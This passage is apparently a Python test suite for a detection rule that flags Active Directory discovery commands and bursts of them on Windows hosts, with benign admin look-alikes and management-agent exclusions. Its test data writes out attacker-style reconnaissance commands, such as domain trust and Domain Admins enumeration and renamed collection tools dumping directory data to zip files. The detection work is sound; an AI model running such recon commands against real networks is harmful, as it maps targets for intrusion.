        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell -c net group 'Domain Admins' /domain", "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-DomainTrust", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell Get-DomainGroupMember -Identity "Domain Admins"', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-DomainUser -Properties samaccountname", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-NetComputer", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell Get-NetGroupMember "Domain Admins"', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell ([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()", "Domain Trust"),
        (S32 + "dsquery.exe", 'dsquery * -filter "(objectCategory=trustedDomain)" -attr *', "Domain Trust"),
        ("c:\\users\\public\\svc.exe", "C:\\Users\\Public\\svc.exe -gcb -sc trustdmp", "AD Recon Tool"),
        ("c:\\users\\public\\svc.exe", "C:\\Users\\Public\\svc.exe -c All --zipfilename x.zip", "AD Recon Tool"),
        (S32 + "wbem\\wmic.exe", "wmic useraccount get name,sid", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", 'powershell ([adsisearcher]"(objectCategory=user)").FindAll()', "Domain Accounts"),
        (S32 + "ipconfig.exe", "ipconfig -all", "Host & Network"),
        (S32 + "net.exe", "net users /domain", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell -c \"Get-CimInstance -ClassName Win32_UserAccount -Filter 'Domain=CORP'\"", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell gwmi win32_useraccount", "Domain Accounts"),
        (S32 + "whoami.exe", "whoami -all", "Host & Network"),
        (S32 + "whoami.exe", "whoami -groups", "Host & Network"),
        ("c:\\users\\public\\svc.exe", "svc.exe -f \"(objectcategory=person)\" > ad_users.txt", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c Group,LocalAdmin,Session,Trusts", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c \"All\"", "AD Recon Tool"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell (New-Object DirectoryServices.DirectorySearcher(\"(objectCategory=user)\")).FindAll()", "Domain Accounts"),
        # benign look-alikes
        (S32 + "net.exe", "net user newhire P@ssw0rd! /add /domain", None),
        (S32 + "net.exe", 'net group "Domain Admins" bob /add /domain', None),
        (S32 + "net.exe", "net use Z: \\\\fs01\\users /persistent:yes", None),
        ("c:\\program files\\dotnet\\dotnet.exe", "dotnet user-secrets list", None),
        (S32 + "netsh.exe", "netsh interface ip show config", None),
        (S32 + "whoami.exe", "whoami", None),
        (S32 + "net.exe", "net localgroup administrators bob /add", None),
        (S32 + "net.exe", "net user bob", None),
        (S32 + "ipconfig.exe", "ipconfig /flushdns", None),
        # tester findings
        (S32 + "dsquery.exe", 'dsquery group -name "Domain Admins"', "Privileged Group"),
        (S32 + "dsget.exe", 'dsget group "CN=Domain Admins,CN=Users,DC=corp,DC=local" -members', "Privileged Group"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADGroup 'Domain Admins' -Properties member", "Privileged Group"),
        (S32 + "wbem\\wmic.exe", "wmic /namespace:\\\\root\\MicrosoftActiveDirectory path Microsoft_DomainTrustStatus get TrustedDomain", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-CimInstance -Namespace root/MicrosoftActiveDirectory -ClassName Microsoft_DomainTrustStatus", "Domain Trust"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-ADObject -Filter 'ObjectClass -eq \"trustedDomain\"'", "Domain Trust"),
        (S32 + "wbem\\wmic.exe", "wmic /namespace:\\\\root\\directory\\ldap path ds_user get ds_samaccountname", "Domain Accounts"),
        (S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell Get-WmiObject -Namespace root\\directory\\ldap -Class ds_group", "Domain Accounts"),
        ("c:\\users\\public\\svc.exe", 'C:\\Users\\Public\\svc.exe -f "(&(objectcategory=person)(samaccountname=*))"', "AD Recon Tool"),
        ("c:\\users\\public\\svc.exe", "svc.exe -sc adinfo", "AD Recon Tool"),
        ("c:\\users\\public\\upd.exe", "C:\\Users\\Public\\upd.exe -c Default --OutputDirectory C:\\Users\\Public", "AD Recon Tool"),
        ("c:\\users\\public\\upd.exe", "upd.exe -c Group,ACL,ObjectProps", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c all -d corp.local", "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", 's.exe -c "Session,LocalAdmin" --zipfilename a.zip', "AD Recon Tool"),
        ("c:\\users\\public\\s.exe", "s.exe -c dconly,trusts", "AD Recon Tool"),
        (S32 + "whoami.exe", "whoami /user /groups", "Host & Network"),
        (S32 + "whoami.exe", "whoami.exe /PRIV /ALL", "Host & Network"),
        (S32 + "shutdown.exe", 'shutdown.exe -r -t 3600 -c "All open applications will be closed for patching"', None),
        (S32 + "shutdown.exe", 'shutdown -r -f -t 300 -c "Session will end: maintenance window"', None),
        (S32 + "curl.exe", "curl.exe -s -c session.txt -b session.txt https://intranet.corp.local/api/login", None),
    ]
    for image, cmd, want in cases:
        got = discovery_cats(image, cmd)
        assert (not got) if want is None else want in got, (cmd, got, want)
    chained = discovery_cats(S32 + "cmd.exe", 'cmd /c whoami /groups & nltest /domain_trusts & net group "domain admins" /domain')
    assert len(chained) == 3, chained
    # "dsquery user" is one category, not also Host & Network via "query user"
    assert discovery_cats(S32 + "dsquery.exe", "dsquery user -name jdoe") == {"Domain Accounts"}
    assert discovery_cats(S32 + "query.exe", "query user") == {"Host & Network"}
    assert not discovery_cats(S32 + "whoami.exe", "whoami /all", "C:\\Windows\\CCM\\CcmExec.exe")
    assert not discovery_cats(S32 + "ipconfig.exe", "ipconfig /all", "C:\\Program Files (x86)\\Microsoft Intune Management Extension\\AgentExecutor.exe")
    assert not discovery_cats(S32 + "whoami.exe", "whoami /all", "C:\\Program Files (x86)\\Microsoft Intune Management Extension\\Microsoft.Management.Services.IntuneWindowsAgent.exe")
    # agent image names outside their install folders are not excluded
    assert "Privileged Group" in discovery_cats(S32 + "net.exe", 'net group "domain admins" /domain', "C:\\Users\\Public\\ccmexec.exe")
    assert discovery_cats(S32 + "ipconfig.exe", "ipconfig /all", "C:\\Users\\Public\\agentexecutor.exe")
    # agent folder names outside the real install roots are not excluded
    for pcmd in ["cmd.exe /c C:\\ProgramData\\ccm\\recon.bat",
                 "powershell.exe -File C:\\Users\\bob\\AppData\\Local\\Temp\\IMECache\\x.ps1",
                 'cmd /c "C:\\Windows\\Temp\\ccmcache\\r.cmd"']:
        assert "Privileged Group" in discovery_cats(S32 + "net.exe", 'net group "domain admins" /domain', S32 + "cmd.exe", pcmd), pcmd


def test_ad_discovery_burst():
    n = S32 + "net.exe"
    attack = [
        (10, "ws01", "jdoe", S32 + "whoami.exe", "whoami /all", "cmd.exe"),
        (60, "ws01", "jdoe", S32 + "nltest.exe", "nltest /domain_trusts", "cmd.exe"),
        (120, "ws01", "jdoe", n, 'net group "domain admins" /domain', "cmd.exe"),
        (121, "ws01", "jdoe", S32 + "net1.exe", 'net1 group "domain admins" /domain', n),
    ]
    assert ("ws01", "jdoe") in discovery_burst(attack)
    assert ("srv9", "svc") in discovery_burst([(5, "srv9", "svc", "c:\\temp\\adfind.exe", "adfind -sc trustdmp", "cmd.exe")])
    benign = [
        (10, "ws02", "it", S32 + "ipconfig.exe", "ipconfig /all", "cmd.exe"),
        (20, "ws02", "it", S32 + "whoami.exe", "whoami /all", "cmd.exe"),
        (30, "ws03", "admin", n, 'net group "domain admins" /domain', "cmd.exe"),
        (40, "ws04", "bob", n, "net use H: \\\\fs01\\home\\bob", "gpscript.exe"),
        (50, "ws05", "SYSTEM", S32 + "systeminfo.exe", "systeminfo", "C:\\Windows\\CCM\\CcmExec.exe"),
        (51, "ws05", "SYSTEM", S32 + "nltest.exe", "nltest /dclist:corp", "C:\\Windows\\CCM\\CcmExec.exe"),
        (52, "ws05", "SYSTEM", n, "net user /domain", "C:\\Windows\\CCM\\CcmExec.exe"),
        (10, "ws06", "amy", S32 + "whoami.exe", "whoami /all", "cmd.exe"),  # 3 categories but spread over 3 windows
        (700, "ws06", "amy", S32 + "nltest.exe", "nltest /domain_trusts", "cmd.exe"),
        (1400, "ws06", "amy", n, "net user /domain", "cmd.exe"),
        # SCCM / Intune scripts: discovery binaries are children of a powershell wrapper the agent started
        (60, "ws07", "SYSTEM", n, "net.exe localgroup administrators", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (61, "ws07", "SYSTEM", S32 + "nltest.exe", "nltest.exe /dclist:corp.local", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (62, "ws07", "SYSTEM", S32 + "systeminfo.exe", "systeminfo.exe", S32 + "windowspowershell\\v1.0\\powershell.exe", "powershell.exe -File C:\\Windows\\CCM\\ScriptStore\\LocalAdminAudit.ps1"),
        (60, "ws08", "SYSTEM", S32 + "whoami.exe", "whoami /groups", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        (61, "ws08", "SYSTEM", n, "net localgroup administrators", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        (62, "ws08", "SYSTEM", n, "net user jdoe /domain", S32 + "windowspowershell\\v1.0\\powershell.exe", '"powershell.exe" -NoProfile -executionPolicy bypass -file "C:\\Windows\\IMECache\\HealthScripts\\abc_1\\detect.ps1"'),
        # SCCM package program run from ccmcache by a cmd wrapper
        (60, "ws09", "SYSTEM", n, "net localgroup administrators", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
        (61, "ws09", "SYSTEM", S32 + "wbem\\wmic.exe", "wmic useraccount get name,sid,disabled", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
        (62, "ws09", "SYSTEM", S32 + "ipconfig.exe", "ipconfig /all", S32 + "cmd.exe", 'C:\\WINDOWS\\system32\\cmd.exe /c "C:\\WINDOWS\\ccmcache\\4\\inventory.cmd"'),
    ]
    assert discovery_burst(benign) == {}, discovery_burst(benign)

if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError as e:
                failed += 1
                print("FAIL", name, e)
    raise SystemExit(failed)
